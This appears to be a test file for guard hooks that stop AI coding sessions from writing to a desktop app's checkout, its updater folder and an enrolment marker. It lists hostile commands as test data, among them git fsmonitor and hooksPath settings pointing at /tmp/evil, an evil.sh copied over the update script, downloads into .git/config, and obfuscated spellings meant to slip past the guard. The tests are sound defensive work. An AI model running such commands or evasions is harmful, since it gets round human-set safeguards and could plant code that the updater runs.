    expect(readFileSync(file, 'utf8')).toBe(first)
  })

  test('--remove undoes it', () => {
    expect(runInstallGuards(install, ['--remove'], io().io)).toBe(0)
    expect(existsSync(file)).toBe(false)
    expect(existsSync(join(home, 'guards'))).toBe(false)
    expect(runInstallGuards(install, ['--remove'], io().io)).toBe(0)
  })
})

const hookCommand = () =>
  JSON.parse(readFileSync(join(home, 'guards', 'settings.json'), 'utf8')).hooks.PreToolUse[0].hooks[0].command as string
const sha = () => /--sha ([0-9a-f]{64})/.exec(hookCommand())?.[1] as string
/** The rules file the installed hook names: its own file, by hash (install.ts rulesFileFor). */
const rulesPath = () => JSON.parse(/--config ("(?:[^"\\]|\\.)*")/.exec(hookCommand())?.[1] as string) as string

const preload = join(root, 'trap.ts')
async function runGuardHookProcess(stdin: string, extra = ['--sha', sha()], failure?: string, worker = true) {
  const cli = join(import.meta.dir, '..', 'src', 'cli.ts')
  const argv = [process.execPath, '--preload', preload, cli, 'guard-hook', '--config', rulesPath(), ...extra]
  const env = { TALOS_TEST_ROOT: root, HOME: userHome, TALOS_APP_WORKER_THREAD: worker ? 'trip' : undefined }
  const p = Bun.spawn(argv, {
    stdin: new Response(stdin),
    stdout: 'pipe',
    stderr: 'pipe',
    env: bridgeChildEnv(argv, { ...env, FAIL_HOOK: failure }).env,
  })
  const [out, err, code] = await Promise.all([new Response(p.stdout).text(), new Response(p.stderr).text(), p.exited])
  if (code !== 0) throw new Error(`guard-hook exited with ${code}: ${err.trim()}`)
  if (!out) return 'allow'
  const hook = JSON.parse(out).hookSpecificOutput
  expect(hook.hookEventName).toBe('PreToolUse')
  expect(hook.permissionDecisionReason).toMatch(/\S/)
  return hook.permissionDecision
}

describe('guard-hook process', () => {
  beforeEach(() => {
    expect(runInstallGuards(install, [], { out: () => {}, err: () => {} })).toBe(0)
    writeFileSync(
      preload,
      String.raw`Bun.plugin({ name: 'guard imports', setup(build) {
        build.onLoad({ filter: /(cli-main|main-wake|protocol[/\\]src[/\\]index)\.ts$/ }, () => process.exit(91))
        const filter = process.env.FAIL_HOOK === 'refusal' ? /cli-refusal\.ts$/ : /guards[/\\]hook\.ts$/
        if (process.env.FAIL_HOOK) build.onLoad({ filter }, () => ({
          loader: 'js', contents: process.env.FAIL_HOOK === 'run'
            ? "export async function mainGuardHook() { throw Error('run failed') }" : "throw Error('load failed')"
        }))
      } })`,
    )
  })
  const ls = JSON.stringify({ tool_name: 'Bash', tool_input: { command: 'ls' } })
  const ask = (extra: string[]) => runGuardHookProcess(ls, extra, undefined, false)
  const decision = (o: Record<string, unknown>) => runGuardHookProcess(JSON.stringify(o))

  const HOOK_MS = t(10_000)
  test(
    'a thread gets the guard decision without loading the full CLI, including when the hook fails',
    async () => {
      expect(await decision({ tool_name: 'Bash', tool_input: { command: 'claude plugin install x' } })).toBe('deny')
      expect(await runGuardHookProcess('not json')).toBe('deny')
      expect(await runGuardHookProcess(ls, ['--sha', '0'.repeat(64)])).toBe('deny')
      for (const fail of ['load', 'run', 'refusal']) expect(await runGuardHookProcess(ls, undefined, fail)).toBe('deny')
    },
    HOOK_MS,
  )

  test(
    'uses the hook working directory when deciding where an archive would unpack',
    async () => {
      const unpack = (cwd: unknown) => decision({ cwd, tool_name: 'Bash', tool_input: { command: 'tar xf a.tar' } })
      // a cwd that is not a string is ignored, not trusted
      expect(await Promise.all([unpack(join(home, 'workers')), unpack(42)])).toEqual(['deny', 'allow'])
    },
    HOOK_MS,
  )

  test(
    'refuses an ordinary command without the installed hash, and once the installed rules are edited',
    async () => {
      expect(await Promise.all([ask(['--sha', sha()]), ask([])])).toEqual(['allow', 'deny'])
      const rules = rulesPath()
      const original = readFileSync(rules, 'utf8')
      try {
        writeFileSync(rules, JSON.stringify({ ...JSON.parse(original), writeDenied: [], protectedPaths: [] }))
        expect(await ask(['--sha', sha()])).toBe('deny')
      } finally {
        writeFileSync(rules, original)
      }
    },
    HOOK_MS,
  )
})

describe('the guards reach every start', () => {
  test('withGuardsSettings: the guards and the computer-use deny in one --settings first; without the guards, the deny alone', () => {
    runInstallGuards(install, ['--remove'], { out: () => {}, err: () => {} })
    const plain = withGuardsSettings(['--x'], home)
    expect(plain.flags[0]).toBe('--settings')
    expect(plain.flags[1]).toBe(quietInline())
    expect(plain.flags.slice(2)).toEqual(['--x'])
    runInstallGuards(install, [], { out: () => {}, err: () => {} })
    expect(withGuardsSettings(['--x'], home)).toEqual({
      flags: ['--settings', join(home, 'guards', 'main-launch.json'), '--x'],
    })
  })
  test("the owner's own --settings stays in place, the deny beside it; the guards are off and that is said", () => {
    const r = withGuardsSettings(['--settings', '/x.json'], home)
    expect(r.flags).toEqual(['--disallowedTools', 'mcp__computer-use', '--settings', '/x.json'])
    expect(r.warning).toContain('NOT active')
    expect(r.warning).not.toContain("Claude Code's own computer use is NOT turned off")
    expect(withGuardsSettings(['--settings=/x.json'], home).warning).toContain('NOT active')
  })
})

describe("the Mac app's own folder (app.talos.desktop): a session reads it, never writes it", () => {
  // The app keeps its git checkout and its update files here. A session that could write
  // .git/config, a hook or a ref there would get its code run by the updater (docs/SECURITY.md, updater trust).
  const appDir = join(userHome, 'Library', 'Application Support', 'app.talos.desktop')
  mkdirSync(join(appDir, 'checkout', '.git'), { recursive: true })
  const viaLink = join(root, 'link-to-app')
  symlinkSync(appDir, viaLink)
  const spaced = (p: string) => p.replace(/ /g, ' ')

  test('the file tools: Write, Edit, MultiEdit and NotebookEdit, however the path is spelled', () => {
    const files = [
      join(appDir, 'checkout', '.git', 'config'),
      join(appDir, 'checkout', '.git', 'hooks', 'post-checkout'),
      join(appDir, 'checkout', 'package.json'),
      join(appDir, 'new-file'),
      join(appDir, 'checkout', 'x', '..', '.git', 'HEAD'),
      join(viaLink, 'checkout', '.git', 'config'),
      '~/Library/Application Support/app.talos.desktop/checkout/.git/config',
      join(userHome, 'LIBRARY', 'application support', 'App.Talos.Desktop', 'checkout', '.git', 'config'),
    ]
    for (const tool of ['Write', 'Edit', 'MultiEdit', 'NotebookEdit'])
      for (const f of files) {
        const input = tool === 'NotebookEdit' ? { notebook_path: f } : { file_path: f }
        expect(guardDecision({ tool_name: tool, tool_input: input }, cfg), `${tool} ${f}`).toBeDefined()
      }
  })

  test('reading stays allowed: the file tools that read, and shell commands that only read', () => {
    for (const tool of ['Read', 'Grep', 'Glob'])
      expect(
        guardDecision({ tool_name: tool, tool_input: { file_path: join(appDir, 'checkout', '.git', 'config') } }, cfg),
        tool,
      ).toBeUndefined()
    for (const c of [
      `cat "${appDir}/checkout/package.json"`,
      `ls -la "${appDir}"`,
      `grep -r fsmonitor "${appDir}/checkout/.git/config"`,
      `git -C "${appDir}/checkout" log -1`,
      `git -C "${appDir}/checkout" status`,
      `git -C "${appDir}/checkout" rev-parse HEAD`,
      `git -C "${appDir}/checkout" diff HEAD`,
      `git -C "${appDir}/checkout" branch --list`,
      `cp "${appDir}/checkout/package.json" /tmp/copy.json`,
      `cat ~/Library/Application Support/app.talos.desktop/checkout/package.json`,
      `echo hello > /tmp/not-there.txt`,
      `cp /tmp/a "${userHome}/Library/Application Support/Other/b"`,
    ])
      expect(bash(c), c).toBeUndefined()
  })

  test('shell commands that write there are refused: redirects, cp, mv, rm, tee, sed -i, an interpreter, git', () => {
    for (const c of [
      `echo x > "${appDir}/checkout/package.json"`,
      `echo x >> ${spaced(appDir)}/checkout/.git/config`,
      `echo x > ~/Library/Application Support/app.talos.desktop/checkout/.git/hooks/post-checkout`,
      `echo x > "$HOME/Library/Application Support/app.talos.desktop/f"`,
      `cp /tmp/x "${appDir}/checkout/.git/config"`,
      `mv /tmp/x "${appDir}/checkout/.git/config"`,
      `rm -rf "${appDir}/checkout"`,
      `rm "${appDir}/checkout/package.json"`,
      `echo x | tee "${appDir}/checkout/.git/config"`,
      `sed -i '' s/a/b/ "${appDir}/checkout/.git/config"`,
      `python3 -c "open('${appDir}/checkout/.git/config','w')"`,
      `git -C "${appDir}/checkout" config core.fsmonitor /tmp/evil`,
      `git -C "${appDir}/checkout" checkout --detach abc123`,
      `git -C "${appDir}/checkout" reset --hard abc123`,
      `git -C "${appDir}/checkout" update-ref refs/heads/main abc123`,
      `git -C "${appDir}/checkout" commit -m x`,
      `git -C "${appDir}/checkout" branch -f main abc123`,
      `cd "${appDir}/checkout" && git checkout --detach abc123`,
      `cd "${appDir}" && rm -rf checkout`,
      `echo x > ${viaLink}/checkout/.git/config`,
      `echo x > "${userHome}/LIBRARY/application support/APP.TALOS.DESKTOP/checkout/.git/config"`,
      `git -C "${userHome}/library/application support/app.talos.desktop/checkout" config core.hooksPath /tmp/h`,
    ])
      expect(bash(c), c).toBeDefined()
  })

  test('the permission rule: one Edit( ) rule for the folder (and its contents), no lower-case copies', () => {
    const real = realpathSync(userHome)
    const folder = join(real, 'Library', 'Application Support', 'app.talos.desktop')
    const rules = denyRules(cfg).filter((r) => r.toLowerCase().includes('app.talos.desktop'))
    expect(rules.sort()).toEqual([`Edit(/${folder}/**)`, `Edit(/${folder})`].sort())
  })
})

describe("the updater's working folder, <Talos home>/auto-update (the copied apply script bash runs, pending.json, check-now.json)", () => {
  const dir = join(home, 'auto-update')
  mkdirSync(dir, { recursive: true })
  test('shell writes are refused, reads are not', () => {
    for (const c of [
      `echo x > "${dir}/pending.json"`,
      `cp /tmp/evil.sh "${dir}/auto-update-apply.sh"`,
      `mv /tmp/evil.sh ${dir}/auto-update-apply.sh`,
      `sed -i "" s/a/b/ ${dir}/auto-update-apply.sh`,
      `rm ${dir}/pending.json`,
      'echo x > $TALOS_APP_HOME/auto-update/check-now.json',
    ])
      expect(bash(c), c).toBeDefined()
    for (const c of [`cat "${dir}/pending.json"`, `ls -la ${dir}`, `cp ${dir}/pending.json /tmp/p.json`])
      expect(bash(c), c).toBeUndefined()
  })
})

describe("more ways to write the app's folders: links, downloads, unpacking, cp -t, find, the data-volume spelling", () => {
  const appDir = join(userHome, 'Library', 'Application Support', 'app.talos.desktop')
  const dir = join(home, 'auto-update')
  test('refused (a tripwire, not a fence)', () => {
    for (const c of [
      `ln "${appDir}/checkout/.git/config" /tmp/hard-link`,
      `ln /tmp/x "${appDir}/checkout/.git/hooks/post-checkout"`,
      `ln -s "${appDir}/checkout" /tmp/soft`,
      `ln ${dir}/pending.json /tmp/p`,
      `curl -o "${appDir}/checkout/.git/config" https://example.com/x`,
      `curl --output ${dir}/auto-update-apply.sh https://example.com/x`,
      `cd "${appDir}/checkout" && curl -O https://example.com/x`,
      `wget -O "${appDir}/checkout/.git/config" https://example.com/x`,
      `cd ${dir} && wget https://example.com/x`,
      `tar -C "${appDir}" -xf /tmp/x.tar`,
      `tar -xf /tmp/x.tar -C ${dir}`,
      `cp -t "${appDir}/checkout" /tmp/a /tmp/b`,
      `find "${appDir}/checkout" -name x -delete`,
      `find ${dir} -exec rm {} +`,
    ])
      expect(bash(c), c).toBeDefined()
    for (const c of [
      `tar -C "${appDir}" -czf /tmp/o.tgz .`,
      `find "${appDir}" -name x`,
      'curl -o /tmp/y https://example.com/x',
      'wget -O /tmp/y https://example.com/x',
    ])
      expect(bash(c), c).toBeUndefined()
  })
  test("macOS's other spelling of the same folder (/System/Volumes/Data) is the same folder", () => {
    const mac = buildGuardConfig({
      home: '/Users/alex/.config/talos/app',
      checkout,
      claudeHome,
      userHome: '/Users/alex',
    })
    const folder = '/Users/alex/Library/Application Support/app.talos.desktop'
    const data = `/System/Volumes/Data${folder}`
    const w = (file_path: string) => guardDecision({ tool_name: 'Write', tool_input: { file_path } }, mac)
    const b = (command: string) => guardDecision({ tool_name: 'Bash', tool_input: { command } }, mac)
    expect(w(`${folder}/checkout/.git/config`)).toBeDefined()
    expect(w(`${data}/checkout/.git/config`)).toBeDefined()
    expect(b(`echo x > "${data}/checkout/.git/config"`)).toBeDefined()
    expect(b(`rm -rf "${data}/checkout"`)).toBeDefined()
    expect(b(`cat "${data}/checkout/package.json"`)).toBeUndefined()
  })
})

describe('the own-window enrolment pins with no words compared, so no session runs it', () => {
  test('any command text that holds its name is refused, however the program is spelled', () => {
    for (const cmd of [
      'talos-app enroll-own-window',
      'talos enroll-own-window',
      '/usr/local/bin/talos-app enroll-own-window',
      'talos-app "enroll-own"-window',
      'talos-app enroll\\-own-window',
      'TALOS-APP ENROLL-OWN-WINDOW',
      'node x enroll-own-window',
      'bunx talos-app enroll-own-window',
      'bun apps/bridge/src/cli.ts enroll-own-window',
      'env -u CLAUDECODE talos-app enroll-own-window',
      'bash -c "talos-app enroll-own-window"',
      'echo $(talos-app enroll-own-window)',
      'talos-app enroll-own-{window,}',
      'talos-app enroll-own-${x:-window}',
      'talos-app enroll-own-$x',
      `bun -e "import('./apps/bridge/src/own-window.ts').then((m) => m.cmdOwnWindow())"`,
    ])
      expect(bash(cmd)?.deny, cmd).toContain('enroll-own-window')
    expect(denyRules(cfg)).toContain('Bash(talos-app enroll-own-window:*)')
  })
  test("Talos's program runs only with a command name that is written out", () => {
    for (const cmd of [
      'talos-app $a-own-window',
      't=talos-app; $t $a-own-window',
      'talos-app {enroll,}-own-window',
      'a=enroll; env -u CLAUDECODE -u TALOS_SESSION_ROLE talos-app $a-own-$b',
      'talos-app "$x"',
      'talos-app enr{oll,}-$y',
      'bun apps/bridge/src/cli.ts `cat name`',
      'bash -c "talos-app $x"',
      'echo "$(talos-app $x)"',
      'for c in a; do talos-app $c; done',
      'printf x | xargs talos-app',
      'printf x | xargs -I % env talos-app --quiet [e]nroll',
      'xargs -n1 talos-app < f',
      'talos-app >/dev/null $x',
      '>o talos-app 2> e $x',
      'talos-app &>o $x',
      'talos-app @(enroll)-own*',
      'find . -exec talos-app $y \\;',
      'timeout 5 bunx talos-app $x',
      'sudo -u me talos-app $x',
      'bun x talos-app $x',
      'cd apps/bridge/src && bun cli.ts $x',
      'trap "talos-app $x" EXIT',
    ])
      expect(bash(cmd)?.deny, cmd).toContain('Talos guard')
    for (const cmd of [
      'talos-app status',
      'talos-app search "$q"',
      'talos-app --help',
      'grep -rn talos $dir',
      'ls talos-app *',
      'cp talos-app $dest',
      'node cli.js $file',
      'bun cli.ts $dir',
      'npx tsx src/cli.ts "$1"',
      'bun test cli.ts $x',
      'sudo cp talos $d',
      'time grep talos $f',
      'if grep -q talos $f; then echo talos $f; fi',
      'npm install talos $x',
      'bash build.sh talos $x',
      'while read x; do echo talos $x; done',
      'env A=1 python3 x.py talos $x',
      'find . -name talos -newer $x',
      'git commit -m "talos-app $x says more"',
      'git commit -m "the **own-window** part, see `own-window`"',
      'cat $dir/own-window.ts',
    ])
      expect(bash(cmd), cmd).toBeUndefined()
  })
  test('the file that keeps it to one run is not removed or written', () => {
    expect(bash(`rm ${home}/own-window-used`)).toBeDefined()
    expect(bash('rm "$HOME/.config/talos/own-window-used"')).toBeDefined()
    expect(bash('cd ~/.config && rm talos/app/own-window-"used"')).toBeDefined()
    expect(bash('git add apps/bridge/src/own-window.ts apps/bridge/test/own-window.test.ts')).toBeUndefined()
    expect(write(join(home, 'own-window-used'))).toBeDefined()
    expect(HOME_NEVER).toContain('own-window-used')
    expect(HOME_WRITE_DENIED).toContain('own-window-used')
  })
})
